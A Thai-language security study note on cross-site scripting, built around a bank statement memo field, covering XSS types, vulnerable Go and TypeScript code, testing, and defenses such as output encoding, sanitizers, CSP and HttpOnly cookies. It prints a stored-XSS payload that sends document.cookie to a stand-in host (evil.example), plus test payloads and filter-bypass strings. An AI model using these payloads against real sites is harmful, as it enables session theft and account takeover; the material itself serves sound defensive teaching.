---
title: 02 XSS
tags:
  - security
  - systemdesign
  - xss
  - cookie
---

หน้าเว็บส่วนใหญ่ต้องแสดงข้อมูลที่ User คนอื่นพิมพ์เข้ามา เช่น App ธนาคารที่แสดงบันทึกช่วยจำซึ่งผู้โอนพิมพ์ไว้ ให้ผู้รับเห็นในหน้ารายการเดินบัญชี

**ปัญหาคือ**ถ้า Developer เอาข้อมูลนั้นไปใส่ใน HTML ตรงๆ Attacker ก็สามารถพิมพ์ HTML หรือ JavaScript เข้ามาแทนข้อความได้ แล้ว Browser ของเหยื่อก็จะรัน Script นั้นให้ เสมือนว่าเป็น Code ของเว็บธนาคารเอง เราเรียกการโจมตีแบบนี้ว่า **XSS (Cross-Site Scripting)**

ถ้าเทียบกับ [[01 SQL Injection|SQL Injection]] ต้นเหตุของ XSS ก็คือเรื่องเดียวกัน นั่นคือระบบเอา Data กับ Code มาปนกัน แต่สิ่งที่ต่างกันคือ คนที่รัน Code ของ Attacker ไม่ใช่ Database แต่เป็น Browser ของเหยื่อแทน ตาม Flow นี้...

![[xss_overview.png]]

---

## 1. XSS คืออะไร

สมมติว่าหน้ารายการเดินบัญชีสร้าง HTML ของแต่ละรายการแบบนี้ โดยแทน amount และ memo ด้วยข้อมูลจาก Database

```html
<tr>
  <td>{amount}</td>
  <td>{memo}</td>
</tr>
```

ถ้าผู้โอนปกติพิมพ์ `ค่าเช่า` เข้ามา หน้าเว็บก็จะแสดงคำว่า `ค่าเช่า` ตามที่ตั้งใจไว้ แต่ถ้า Attacker โอนเงิน 1 บาทมาให้เหยื่อ (amount = 1) แล้วใส่ Memo ว่า...

```html
<img src="x" onerror="fetch('https://evil.example/steal?d=' + document.cookie)" />
```

ไอ่ input นี้ของ Attacker ก็จะเข้าไปอยู่ใน Database แล้วพอ User เข้ามาอ่าน ก็จะเป็นการดึงค่า input ของ Attacker ไปอ่าน ก็คือ HTML ที่ Browser ของเหยื่อได้รับก็จะกลายเป็น...

```html
<tr>
  <td>1.00</td>
  <td><img src="x" onerror="fetch('https://evil.example/steal?d=' + document.cookie)" /></td>
</tr>
```

ผลที่เกิดขึ้นคือ...

1. Browser ของเหยื่อเห็น Tag `<img>` จึงพยายามโหลดรูปจาก `x` แต่เพราะรูปนี้ไม่มีอยู่จริง Browser ก็เลยไปเรียก `onerror` ที่ Attacker เขียนไว้แทน
2. Script ของ Attacker จึงได้รันบนหน้าเว็บของธนาคาร แล้วส่ง Cookie ของเหยื่อออกไปที่ Server ของ Attacker -> ไอ่ตรง d=' + document.cookie นั่นแหละที่เป็นการบอกว่าใน Cookie ของ User มีข้อมูลอะไรบ้าง จากนั้นก็เอา Cookie นั้นไปสวมรอยเป็น User แทน

ตัวอย่างข้างบนนี้เรียกว่า **Stored XSS** เพราะ Payload (ข้อความอันตรายที่ Attacker ใส่เข้ามา) ถูกเก็บไว้ใน Database แล้วรันกับทุกคนที่เปิดหน้านั้น นอกจากนี้ยังมีอีก 2 แบบ ก็คือ **Reflected XSS** ซึ่ง Payload อยู่ใน URL แล้ว Server สะท้อนกลับมาใน Response ทันที ดังนั้น Attacker จึงต้องหลอกให้เหยื่อคลิกลิงก์นั้นเอง และ **DOM-based XSS** ซึ่ง JavaScript ฝั่ง Client เป็นคนเอาค่าจาก URL ไปใส่ใน HTML เอง โดยที่ Payload ไม่ผ่าน Server เลย

---

## 2. เกิดจากอะไร

ต้นเหตุของ XSS ก็คือ **ระบบเอาข้อมูลของ User ไปวางในตำแหน่งที่ Browser ตีความเป็น Code โดยไม่ Encode ก่อน** เพราะเมื่อ HTML มาถึง Browser แล้ว Browser จะไม่มีทางรู้เลยว่า `<img>` ตัวไหน Developer เป็นคนเขียน และตัวไหน User พิมพ์เข้ามา ดังนั้น Browser จึงสร้างทุก Tag และรันทุก Script ที่เจอเหมือนกันหมด

ตัวอย่าง Code

```go
fmt.Fprintf(w, `
	<tr>
		<td>%.2f</td>
		<td>%s</td>
	</tr>
`, tx.Amount, tx.Memo)
```

```ts
row.innerHTML = `
  <td>${tx.amount.toFixed(2)}</td>
  <td>${tx.memo}</td>
`
```

ทั้ง 2 อัน เป็นการเอา `memo` ต่อเข้าไปใน String ของ HTML ตรงๆ เหมือนกับที่ SQL Injection เอา Input ไปต่อเป็น Query

---

## 3. เช็คยังไง

การเช็ค XSS ทำได้ 3 ทาง ตามช่วงเวลาของการพัฒนา ก็คือ

1. อ่าน Code ก่อน Deploy
2. ลองใส่ Payload ทดสอบเองก่อน
3. ดูสัญญาณใน Production

### 1. อ่าน Code (Static Analysis)

วิธีที่เร็วที่สุดคือการค้นหาจุดที่ข้อมูลถูกใส่ลง HTML โดยไม่ผ่านการ Encode ซึ่งใน TypeScript ก็คือ `innerHTML`, `outerHTML` และ `document.write` รวมถึง `dangerouslySetInnerHTML` ของ React และ `v-html` ของ Vue ส่วนใน Go ก็คือการสร้าง HTML ด้วย `fmt.Fprintf` หรือ `text/template` และการครอบค่าด้วย `template.HTML()` ซึ่งเป็นการบอก `html/template` ว่าค่านี้ปลอดภัยแล้ว ไม่ต้อง Encode

นอกจากนี้ยังมี Tool ที่ช่วยหาให้อัตโนมัติและใส่ไว้ใน CI ได้ เช่น **gosec** (กฎ G203 ตรวจการใช้ `template.HTML` กับข้อมูลที่ไม่ได้ Encode), **eslint-plugin-react** (กฎ `react/no-danger`), **Semgrep** และ **CodeQL**

### 2. ลองใส่ Payload ทดสอบเอง (Dynamic Testing)

การทดสอบแบบนี้ต้องทำบน Environment ของเราเอง หรือระบบที่ได้รับอนุญาตให้ทดสอบเท่านั้น โดยไล่ Payload ทีละขั้นแบบนี้

![[xss_manual_check.png]]

1. Tester ใส่ข้อความที่มีอักขระพิเศษ เช่น `xss123<>"'` ก่อน แล้วเปิด DevTools ดูว่าข้อความนี้ออกมาใน HTML เป็นแบบไหน ถ้าเห็นเป็น `&lt;` แปลว่าระบบ Encode ให้แล้ว แต่ถ้าเห็นเป็น `<` ดิบๆ ก็แปลว่าข้อมูลถูกใส่ลง HTML ตรงๆ
2. ถ้าเห็น `<` ดิบๆ Tester ก็ลองใส่ `<img src=x onerror=alert(1)>` ต่อ ซึ่งถ้ามี Popup เด้งขึ้นมา ก็แปลว่า Browser รัน Script ของ Tester แล้ว
3. แต่ถ้าข้อมูลไปอยู่ใน Attribute เช่น `<input value="...">` Tester จะต้องปิด Attribute ก่อน เช่น ใส่ `" autofocus onfocus="alert(1)` เพราะ `"` ตัวแรกจะไปปิด `value` แล้วเพิ่ม `onfocus` เข้ามาเป็น Attribute ใหม่ ซึ่งถ้า Popup เด้งขึ้นมา ก็แปลว่ามีช่องโหว่เหมือนกัน

หลังจากเจอจุดที่น่าสงสัยแล้ว Tester ก็สามารถใช้ **Burp Suite** (ซึ่งมี DOM Invader ไว้หา DOM-based XSS) หรือ **OWASP ZAP** ยิง Payload ต่อแบบอัตโนมัติได้

### 3. สัญญาณใน Production

- **CSP Violation Report**: ถ้าระบบเปิด Content Security Policy ไว้ (อธิบายในหัวข้อถัดไป) Browser จะส่ง Report กลับมาทุกครั้งที่บล็อก Script แปลกปลอม ดังนั้น Report นี้จึงเป็นสัญญาณที่ชัดที่สุดว่ามีคนพยายามฝัง Script อยู่
- **ข้อมูลใน Database ที่มี Tag HTML**: เช่น Memo ที่มี `<script`, `onerror=` หรือ `javascript:` ซึ่ง User ปกติไม่มีเหตุผลต้องพิมพ์ ดังนั้นถ้าเจอ ก็ควรตามดูว่าข้อมูลนี้ถูกแสดงที่หน้าไหนบ้าง
- **WAF Log**: ถ้ามี WAF (Web Application Firewall) อยู่หน้าระบบ WAF จะบันทึก Request ที่ตรงกับ Pattern ของ XSS ไว้ ทำให้เราเห็นว่าใครกำลังสแกนระบบอยู่
- **Session เดียวถูกใช้จากหลายที่**: ถ้า Session เดียวกันถูกใช้จาก IP หรือประเทศที่ต่างกันในเวลาใกล้ๆ กัน ก็อาจแปลว่า Cookie ถูกขโมยไปแล้ว

---

## 4. ป้องกันยังไง

วิธีป้องกันหลักๆ จะมี 4 ชั้น เรียงจากสำคัญที่สุด ก็คือ

1. Output Encoding ตาม Context
2. Sanitize HTML เมื่อจำเป็นต้องแสดง HTML ของ User
3. Content Security Policy (CSP)
4. ลดความเสียหายเมื่อมีจุดที่หลุด

### 1. Output Encoding ตาม Context

วิธีนี้แก้ที่ต้นเหตุโดยตรง คือ... ก่อนใส่ข้อมูลลง HTML ระบบจะแปลงอักขระพิเศษให้เป็น HTML Entity ก่อน ซึ่ง HTML Entity ก็คือรหัสที่ Browser แสดงออกมาเป็นตัวอักษร แต่ไม่ตีความเป็น Tag เช่น `<` จะถูกแปลงเป็น `&lt;` ดังนั้น Browser ก็จะแสดง `<` บนหน้าจอเฉยๆ แทนที่จะสร้าง Tag ใหม่

![[xss_output_encoding.png]]

1. Backend ดึง Memo `<img src=x onerror=...>` ออกมาจาก Database ตามปกติ
2. ก่อนใส่ลง HTML Template Engine จะแปลง `<`, `>`, `"`, `'` และ `&` ให้เป็น HTML Entity
3. Browser จึงได้รับ `&lt;img src=x ...&gt;` แล้วแสดงออกมาเป็นข้อความบนหน้าจอ โดยไม่สร้าง `<img>` และไม่รัน Script ใดๆ

ในทางปฏิบัติ เราไม่ต้องเขียนตัวแปลงเอง เพราะ Go มี `html/template` (ไม่ใช่ `text/template`) ที่ Encode ให้อัตโนมัติ ส่วนใน TypeScript ก็ให้ใช้ `textContent` แทน `innerHTML` หรือถ้าใช้ React ก็เขียน `{tx.memo}` ใน JSX ได้เลย เพราะ React Encode ให้แล้วเหมือนกัน

```go
var rowTmpl = template.Must(template.New("row").Parse(`
	<tr>
		<td>{{printf "%.2f" .Amount}}</td>
		<td>{{.Memo}}</td>
	</tr>
`))

rowTmpl.Execute(w, tx)
```

```ts
const amountCell = document.createElement("td")
amountCell.textContent = tx.amount.toFixed(2)

const memoCell = document.createElement("td")
memoCell.textContent = tx.memo

row.append(amountCell, memoCell)
```

ทีนี้ สิ่งที่ต้องระวังคือ การ Encode ต้องเลือกให้ตรงกับตำแหน่งที่ข้อมูลไปอยู่ (เรียกว่า Context) เพราะแต่ละตำแหน่งมีอักขระอันตรายไม่เหมือนกัน

| ตำแหน่งของข้อมูล                     | ต้องทำอะไร                                                                                                                                     |
| ------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------- |
| **HTML Body** เช่น `<td>{memo}</td>` | ระบบต้อง Encode `<`, `>` และ `&` เพื่อไม่ให้ Browser สร้าง Tag ใหม่                                                                            |
| **Attribute** เช่น `value="{memo}"`  | ระบบต้องครอบค่าด้วย `"` เสมอ และต้อง Encode `"` กับ `'` ด้วย เพื่อไม่ให้ Attacker ปิด Attribute แล้วเพิ่ม `onfocus` เข้ามาได้                  |
| **URL** เช่น `href="{link}"`         | ระบบต้องอนุญาตเฉพาะ URL ที่ขึ้นต้นด้วย `https:` หรือ `http:` เพราะ `javascript:alert(1)` ไม่มีอักขระพิเศษให้ Encode เลย แต่ก็ยังรัน Script ได้ |
| **ใน `<script>`**                    | ระบบไม่ควรเอาข้อมูลของ User ไปใส่ใน `<script>` ตรงๆ แต่ควรส่งเป็น JSON ผ่าน API แทน                                                            |

ข้อดีของ `html/template` คือมันรู้ Context เอง แล้วเลือกวิธี Encode ให้ถูกแบบอัตโนมัติ เช่น ถ้าใส่ `javascript:alert(1)` ลงใน `href` มันก็จะแทนค่านั้นด้วย `#ZgotmplZ` ให้ทันที แต่ `textContent` ใน TypeScript ใช้ได้กับ HTML Body เท่านั้น ดังนั้นถ้าข้อมูลต้องไปอยู่ใน `href` เราก็ยังต้องเช็คเองว่า URL ขึ้นต้นด้วย `https:`

> [!Question] ทำไมการกรองคำว่า `<script>` ออกถึงไม่พอ?
> เพราะการรัน Script ไม่จำเป็นต้องใช้ `<script>` เลย เช่น `<img onerror>`, `<svg onload>` หรือ `javascript:` ใน `href` นอกจากนี้ Attacker ยังเลี่ยงตัวกรองได้อีก เช่น เขียนเป็น `<ScRiPt>` หรือซ้อนคำเป็น `<scr<script>ipt>` ซึ่งพอระบบกรองคำตรงกลางออกแล้ว ส่วนที่เหลือก็จะกลายเป็น `<script>` พอดี

### 2. Sanitize HTML

มันก็มีบางหน้าจำเป็นต้องแสดง HTML ที่ User พิมพ์มาจริงๆ ซึ่งถ้าเรา Encode ทั้งหมด User ก็จะเห็นเป็น Tag ดิบๆ เต็มหน้าจอ ดังนั้นในกรณีนี้ระบบต้องใช้ Sanitizer แทน โดย Sanitizer คือ Library ที่มีรายการ Tag ที่ปลอดภัย (Allowlist) เช่น `<b>`, `<i>` และ `<a href="https://...">` แล้วลบ Tag กับ Attribute ที่ไม่อยู่ในรายการทิ้งไป

```ts
import DOMPurify from "dompurify"

ticketBody.innerHTML = DOMPurify.sanitize(ticket.body)
```

```go
policy := bluemonday.UGCPolicy()
safeBody := policy.Sanitize(ticket.Body)
```

ตัวอย่างเช่น ถ้า `ticket.body` คือ `<b>ด่วน</b><img src=x onerror=alert(1)>` DOMPurify จะคืนค่ากลับมาเป็น `<b>ด่วน</b><img src="x">` เพราะ `<b>` และ `<img>` อยู่ใน Allowlist แต่ `onerror` ไม่อยู่ จึงถูกลบทิ้งไป

### 3. Content Security Policy (CSP)

CSP คือ Response Header ที่บอก Browser ว่าหน้านี้อนุญาตให้รัน Script และส่ง Request ไปที่ไหนได้บ้าง ดังนั้นต่อให้ Attacker ฝัง Payload เข้ามาได้ Browser ก็จะไม่ยอมรัน Script ที่อยู่นอกเงื่อนไข

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none'; base-uri 'none'; report-to csp-endpoint
Reporting-Endpoints: csp-endpoint="https://bank.example/csp-reports"
```

- **`script-src 'self' 'nonce-r4nd0m'`**: Browser จะรันได้เฉพาะ Script ที่มาจาก Domain ของตัวเอง และ `<script>` ที่มี `nonce` ตรงกับค่านี้เท่านั้น โดย `nonce` คือค่าสุ่มที่ Server สร้างใหม่ทุก Request ทำให้ Attacker เดาไม่ได้ ผลก็คือ Inline Event Handler อย่าง `onerror="..."` ก็จะถูกบล็อกไปด้วย
- **`default-src 'self'`**: Browser จะไม่ยอมให้ `fetch` ไปที่ Domain อื่น ดังนั้นต่อให้ Script รันได้ Script ก็ส่งข้อมูลออกไปที่ `evil.example` ไม่ได้
- **`report-to`**: Browser จะส่ง Violation Report กลับมาที่ระบบ ซึ่งก็คือสัญญาณใน Production ที่พูดถึงในหัวข้อ 3.

แต่ถึงจะดูครอบคลุม CSP ก็ยังเป็นแค่ชั้นเสริม เพราะ CSP ทำงานได้ก็ต่อเมื่อตั้งค่าถูกต้อง เช่น ถ้าระบบยังต้องเปิด `'unsafe-inline'` ไว้ให้ Code เก่าทำงานได้ CSP ก็จะกัน Inline Script ไม่ได้เลย ดังนั้นต้นเหตุก็ยังต้องแก้ด้วย Output Encoding อยู่ดี

### 4. ลดความเสียหายเมื่อมีจุดที่หลุด

- **HttpOnly Cookie**: Cookie ที่ตั้ง `HttpOnly` ไว้จะไม่ถูกอ่านด้วย `document.cookie` (อ่านเพิ่มเติมได้ใน [[04 Cookie|Cookie]]) ดังนั้น Payload ในหัวข้อ 1. ก็จะขโมย Session ของเหยื่อไม่ได้
- **ยืนยันตัวตนซ้ำก่อนทำรายการสำคัญ**: ถึง HttpOnly จะกันการขโมย Cookie ได้ แต่ Script ก็ยังยิง `fetch('/api/v1/transfers')` ได้อยู่ดี เพราะ Browser แนบ Cookie ให้เอง ดังนั้นการโอนเงินควรต้องยืนยันด้วย OTP ที่ส่งไปมือถือ หรือยืนยันใน Mobile App (อ่านเพิ่มเติมได้ใน [[08 MFA|MFA]]) ซึ่ง Script บนหน้าเว็บเข้าไม่ถึง

---
